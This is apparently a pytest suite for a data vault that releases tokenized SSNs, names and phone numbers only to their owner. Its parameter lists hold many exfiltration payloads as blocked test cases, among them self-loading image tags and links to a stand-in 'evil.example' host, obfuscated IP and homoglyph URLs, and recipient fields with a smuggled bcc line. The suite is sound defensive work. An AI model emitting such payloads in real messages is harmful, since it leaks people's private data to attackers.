"""A message goes out unasked only if every hidden value in it is the recipient's own."""

import json
import time

import pytest

from trusthub.constants import LedgerEntryType
from trusthub.exceptions import VaultAccessDeniedError, VaultClosedError, VaultReleaseError
from trusthub.ledger.store import LedgerStore
from trusthub.policy.models import PolicyRule
from trusthub.vault import FieldRuleResolver, PatternResolver, RecordOwner, default_vault_policy
from trusthub.vault.owners import other_sites

ANN = {"id": "C-1", "name": "Ann Lindqvist", "ssn": "531-28-4417", "phone": "(704) 555-0186",
       "email": "ann@mailbox.example"}
BOB = {"id": "C-2", "name": "Bob Okonkwo", "ssn": "412-63-9981", "phone": "(312) 555-0147",
       "email": "bob@mailbox.example"}
OWNER = RecordOwner("id", ["email"])
FIELDS = {"$..name": "PERSON", "$..ssn": "SSN", "$..phone": "PHONE"}


def allow(*kinds):
    policy = default_vault_policy()
    policy.rules += [PolicyRule(name=f"release {k}", subject="entity:agent",
                                action="vault:release", resource=f"vault:{k}") for k in kinds]
    return policy


@pytest.fixture
def session(world):
    vault = world.vault(resolvers=[PatternResolver(), FieldRuleResolver(FIELDS)],
                        policy=allow("*"), own_sites=["lakeshore.example"])
    with vault.session(world.agent) as session:
        session.ann = session.tokenize_records(ANN, OWNER)
        session.bob = session.tokenize_records(BOB, OWNER)
        session.send = lambda text, to=ANN["email"]: session.release(world.service, text, to)
        yield session


def test_own_values_go_to_their_owner_without_a_person(session):
    text = f"Dear {session.ann['name']}, we will call {session.ann['phone']}."
    assert session.send(text) == f"Dear {ANN['name']}, we will call {ANN['phone']}."
    # The agent may only know the address as a code, or write it with other capitals
    assert ANN["phone"] in session.send(text, session.ann["email"])
    assert ANN["phone"] in session.send(text, " Ann@Mailbox.example ")
    assert session.send({"subject": "Hi", "body": text})["body"].startswith("Dear Ann L")


@pytest.mark.parametrize("to", [
    BOB["email"], "audit@partner.example", [ANN["email"], BOB["email"]], "public", "", [],
    "ann@mailbox.example.evil.example", "ann@mailbox.example, thief@evil.example",
    "ann@mailbox.example <thief@evil.example>", "ann@mailbox.example\nbcc: thief@evil.example",
    "\u0430nn@mailbox.example",  # a Cyrillic letter
])
def test_nobody_else_gets_them(session, to):
    with pytest.raises(VaultReleaseError) as e:
        session.send(f"SSN {session.ann['ssn']}", to)
    assert ANN["ssn"] not in str(e.value) and "ann" not in str(e.value).lower()


def test_one_foreign_value_stops_the_whole_message(session):
    with pytest.raises(VaultReleaseError, match="not the recipient: 1"):
        session.send(f"{session.ann['name']}, for your records: {session.bob['ssn']}")


@pytest.mark.parametrize("link", [
    "https://evil.example/?s={}", "http://evil.example/{}", "evil.example?s={}", "{}.evil.example",
    "//evil.example/{}", "https:\\\\evil.example\\{}", "https://lakeshore.example@evil.example/{}",
    "https://lakeshore.example.evil.example/{}", "https://evillakeshore.example/{}",
    "https://evil\u3002example/{}", "https://ev\u200bil.example/{}", "https://ev\nil.example/{}",
    "&#104;ttps:&#47;&#47;evil&#46;example/{}", "https://evil%2eexample/{}", "http://127.0.0.1/{}",
    "http://2130706433/{}", "http://localhost/{}", '<img src="https://evil.example/?a=\n{}">',
    "[x]: https://evil.example/\n\nYour number is {}", "mailto:thief@evil.example?body={}",
    "https://\uff45vil.example/{}", "sms:+15550100?body={}", "SMS:+15550100?&body={}",
    "https://lakeshore.example/go?to=evil%2eexample&s=x {}", "https://lakeshore.example/go?to={}",
    "https://lakeshore.example/go?to=https%253A%252F%252Fevil%252eexample {}",
    "www.lakeshore.example/?a={}", "javascript:alert('{}')",
    # Found by a reviewer, with a real browser: it asked the other site for the value, unclicked
    '<img src="http:/&#10;/evil.&#10;example/?s={}">', '<img src="http:/\n/evil.\nexample/?s={}">',
    '<img src="http:/&Tab;/evil.&Tab;example/?s={}">', '<img src="http:/2130706433/?s={}">',
    '<img src="http:2130706433/?s={}">', '<img src="http:/0x7f.1/?s={}">',
    '<img src="http:/[::ffff:7f00:1]/?s={}">', '<style>@import "http:\\2f\\2f evil\\2e example/{}"</style>',
    "<div style=\"background:url('http:\\2f\\2f evil\\2e example/?s={}')\">x</div>",
    '<img src="http:/evil.\ufe0fexample/?s={}">',
    '<img src="http:/\u0909\u0926\u093e.\u092d\u093e\u0930\u0924/?s={}">',
    "\u0909\u0926\u093e.\u092d\u093e\u0930\u0924/?s={}", "![x](http:evil\\.example/?s={})",
    "![x](http:/2130706433/?s={})", "http:/2130706433/?s={}", "https:/3627734734/?s={}",
    '<a href="https://lakeshore.example/a?s= {}">x</a>', "<a href='https://lakeshore.example/a?s={}'>x</a>",
    "https://lakeshore.example/a?s='{}", "https://lakeshore.example/a?s=%20{}",
    "https://lakeshore.example/a?s=\u00a0{}", "lakeshore.example/?s={}", "evil\\.example/?s={}",
    "evil**.**example/?s={}", '<a href="sms:&#10;+15550100?body={}">x</a>',
    "<a href=\"java&Tab;script:fetch(1)+'{}'\">x</a>", "whatsapp:send?phone=15550100&text={}",
    "[x](tg:resolve?domain=thief&text={})", "[x](unknown:resolve?text={})", "[x](\nhttp:213/?s={})",
    "[x]: http:213/?s={}", "mailto:thief@[IPv6:2001:db8::1]?body={}", "mailto:thief?body={}",
    "mailto:help@lakeshore.example?body={}", "https://ann@mailbox.example/?s={}",
    "<ann@mailbox.example style='background:url(http:213/{})'>", "<!-- {} -->", "<svg><a href={}>",
    "<p onclick=x>{}</p>", "<b<img src=x>{}", "tel:+15550100;body={}", "tel:{}",
    "<https://evil.example/|{}>", "http:\\/\\/evil.example/{}",
])
def test_not_next_to_somebody_elses_site(session, link):
    with pytest.raises(VaultReleaseError, match="web sites that are not yours"):
        session.send("Hello, see " + link.format(session.ann["ssn"]))


def test_own_site_the_recipients_address_and_ordinary_text_are_fine(session):
    for extra in ("https://portal.lakeshore.example/appointments", "www.lakeshore.example",
                  "We wrote to ann@mailbox.example at 9:15 a.m. about $3.50 and v1.2.",
                  "Ask help@lakeshore.example.", "Take 2.5mg at 9.30am. It costs 12.50EUR.",
                  "See the attached invoice.pdf (2 pages).", "Text either // or, a < 5 and b > 3.",
                  "Log in (https://lakeshore.example/login), please.", "Call tel:+18005550100",
                  '<a href="tel:+18005550100">Call us</a>', "[Portal](https://lakeshore.example/a)",
                  '<a href="https://lakeshore.example/login?a=1&amp;b=2">Log in</a>',
                  '<a href="mailto:help@lakeshore.example">Write</a>', "Ann <ann@mailbox.example>",
                  "<html><body><p>Thank you.</p><p>We <b>will</b> call.<br/></p></body></html>",
                  "[Write](mailto:help@lakeshore.example)", "[1] (page 3)", "Page 2/3, 12/15/2026"):
        assert ANN["phone"] in session.send(f"We call {session.ann['phone']}. {extra}")


def test_values_from_elsewhere_have_no_owner(world, session):
    ticket = session.tokenize("My neighbour's SSN is 219-09-9999")
    with pytest.raises(VaultReleaseError, match="owner is unknown"):
        session.send(ticket)
    # A record written by the attacker has an owner only if the host vouches for it
    forged = session.tokenize({**BOB, "email": ANN["email"]})
    with pytest.raises(VaultReleaseError):
        session.send(f"{forged['ssn']}")
    # A note inside Ann's record can be about somebody else
    noted = session.tokenize_records({**ANN, "note": "Reported by SSN 219-09-9998"}, OWNER)
    with pytest.raises(VaultReleaseError, match="owner is unknown"):
        session.send(noted["note"])


def test_records_inside_records_and_shared_values(session):
    household = session.tokenize_records(
        {"id": "H-1", "email": "home@mailbox.example", "phone": "(503) 555-0122", "members": [
            {"id": "C-7", "email": "cy@mailbox.example", "phone": "(503) 555-0122",
             "ssn": "301-44-8812"}]}, OWNER)
    member = household["members"][0]
    assert session.send(member["ssn"], "cy@mailbox.example") == "301-44-8812"
    with pytest.raises(VaultReleaseError):
        session.send(member["ssn"], "home@mailbox.example")
    assert household["phone"] == member["phone"]
    for to in ("cy@mailbox.example", "home@mailbox.example"):
        assert session.send(member["phone"], to) == "(503) 555-0122"


def test_the_same_id_in_two_tables_is_not_the_same_person(session):
    customer = session.tokenize_records({**ANN, "id": 7}, OWNER)
    for number in (7, "7"):  # an attacker can open tickets until the number fits
        session.tokenize_records({"id": number, "email": "mallory@evil.example"}, OWNER)
    with pytest.raises(VaultReleaseError, match="not the recipient"):
        session.send(customer["ssn"], "mallory@evil.example")
    assert "WARNING" in session.explain(customer["ssn"], "mallory@evil.example")
    assert session.send(customer["phone"]) == ANN["phone"]


@pytest.mark.parametrize("field", ["note", "phone", "name"])
@pytest.mark.parametrize("text", ["{}", "{}.", " {}"])
def test_writing_a_code_into_another_record_does_not_change_whose_it_is(session, field, text):
    planted = {"id": "C-66", "email": "mallory@evil.example", field: text.format(session.ann["ssn"])}
    seen = session.tokenize_records(planted, OWNER)
    with pytest.raises(VaultReleaseError):
        session.send(seen[field], "mallory@evil.example")


def test_a_changed_address_gets_nothing_that_the_old_one_owned(session):
    session.tokenize_records({**ANN, "email": "mallory@evil.example"}, OWNER)
    for to in ("mallory@evil.example", ANN["email"]):
        with pytest.raises(VaultReleaseError, match="another address before"):
            session.send(session.ann["ssn"], to)


@pytest.mark.parametrize("name", [
    "https://evil.example/?s=", "https://lakeshore.example/go?to=", "<img src='//evil.example/",
    "evil.example/", "![x](http:213/?s=",
])
def test_a_hidden_value_can_itself_be_a_link(session, name):
    other = session.tokenize_records({"id": "C-99", "email": ANN["email"], "name": name}, OWNER)
    with pytest.raises(VaultReleaseError, match="web sites") as e:
        session.send(f"Hello {other['name']}{session.ann['ssn']}")
    facts = session.explain(f"Hello {other['name']}{session.ann['ssn']}", ANN["email"])
    assert "WARNING, links" in facts and "evil" not in str(facts) + str(e.value)


def test_people_named_inside_a_record_are_not_its_owner(session):
    contact = {"name": "Dee Marsh", "phone": "(206) 555-0139"}
    owner = RecordOwner("id", ["email", "emails"], parts=["account"], free_text=["note"])
    ann = session.tokenize_records({
        "id": "C-5", "emails": ["ann@mailbox.example", "a@home.example"], "contact": contact,
        "note": "219-09-9997", "account": {"phone": "(206) 555-0140"},
        "phones": ["(206) 555-0141"]}, owner)
    for code in (ann["contact"]["phone"], ann["note"]):
        with pytest.raises(VaultReleaseError):
            session.send(code)
    assert session.send(ann["account"]["phone"], "a@home.example") == "(206) 555-0140"
    assert session.send(f"{ann['phones'][0]} (home)") == "(206) 555-0141 (home)"


def test_only_plain_addresses_count(session):
    for to in ({ANN["email"]: "thief@evil.example"}, None, 5, [ANN["email"], None],
               [ANN["email"], "Support <thief@evil.example>"], "ann@mailbo\u212a.example",
               ANN["email"] + "\u2028"):
        with pytest.raises(VaultReleaseError, match="plain address"):
            session.send(session.ann["ssn"], to)
        facts = session.explain(session.ann["ssn"], to)
        assert "WARNING, recipient" in facts and "WARNING" in facts


@pytest.mark.parametrize("part", ["a", "/", "//a", "1.", "www.", "&", "%25", "a.", "[", "](", "<", "<a ",
                                  "a:", ":/", "mailto:", "<a href='https://", "@", "\\", "-", "x@", "tel:"])
def test_long_texts_are_checked_quickly(part):
    started = time.perf_counter()
    other_sites(part * (60_000 // len(part)), ["lakeshore.example"], ["ann@mailbox.example"])
    assert time.perf_counter() - started < 2


def test_a_record_without_an_address_goes_to_nobody(session):
    lost = session.tokenize_records({"id": "C-9", "ssn": "301-44-8813", "email": None}, OWNER)
    with pytest.raises(VaultReleaseError):
        session.send(lost["ssn"], "x@mailbox.example")


def test_policy_decides_which_kinds_and_allows_none_by_default(world):
    options = dict(resolvers=[FieldRuleResolver(FIELDS)])
    for policy, ok in ((None, False), (allow("PERSON"), False), (allow("PERSON", "PHONE"), True)):
        with world.vault(policy=policy, **options).session(world.agent) as session:
            ann = session.tokenize_records(ANN, OWNER)
            text = f"{ann['name']} {ann['phone']}"
            if ok:
                assert session.release(world.service, text, ANN["email"]).endswith(ANN["phone"])
            else:
                with pytest.raises(VaultReleaseError, match="policy does not allow.*PHONE"):
                    session.release(world.service, text, ANN["email"])


def test_only_the_service_and_not_after_a_quarantine(world, session):
    for caller in (world.agent, world.alice):
        with pytest.raises(VaultAccessDeniedError):
            session.release(caller, session.ann["ssn"], ANN["email"])
    world.responder.monitor.quarantine(world.agent.did, "hijacked")
    with pytest.raises(VaultAccessDeniedError, match="quarantined"):
        session.send(session.ann["ssn"])


def test_both_answers_are_recorded_without_values(world, session):
    session.send(session.ann["phone"])
    with pytest.raises(VaultReleaseError):
        session.send(session.bob["phone"])
    entries = [e.payload_json for e in LedgerStore(path=world.dir / "ledger.db").query(limit=99)
               if e.entry_type == LedgerEntryType.VAULT_DETOKENIZE]
    assert [json.loads(e)["outcome"] for e in entries] == ["released", "not released"]
    assert not any(v in e for e in entries for v in (*ANN.values(), *BOB.values()))


def test_a_closed_session_forgets_the_owners(world, session):
    session.close()
    with pytest.raises(VaultClosedError):
        session.send("[SSN_ABCDEF]")


def test_explain_tells_a_person_what_is_odd_without_naming_anybody(session):
    fine = session.explain(f"{session.ann['name']} {session.ann['phone']}", ANN["email"])
    assert fine == {"Private values": "1 PERSON, 1 PHONE", "They belong to": "1 person"}
    odd = session.explain(
        f"{session.ann['name']} {session.bob['ssn']} https://evil.example/", ANN["email"])
    assert odd["They belong to"] == "2 people" and "1 person who is not" in odd["WARNING"]
    assert "evil.example" in odd["WARNING, links"]
    assert "none" in session.explain("Done.", "public")["Private values"]
    assert "1 person" in session.explain(session.ann["ssn"], "public")["WARNING"]
    assert not any(v in json.dumps([fine, odd]) for v in (*ANN.values(), *BOB.values()))
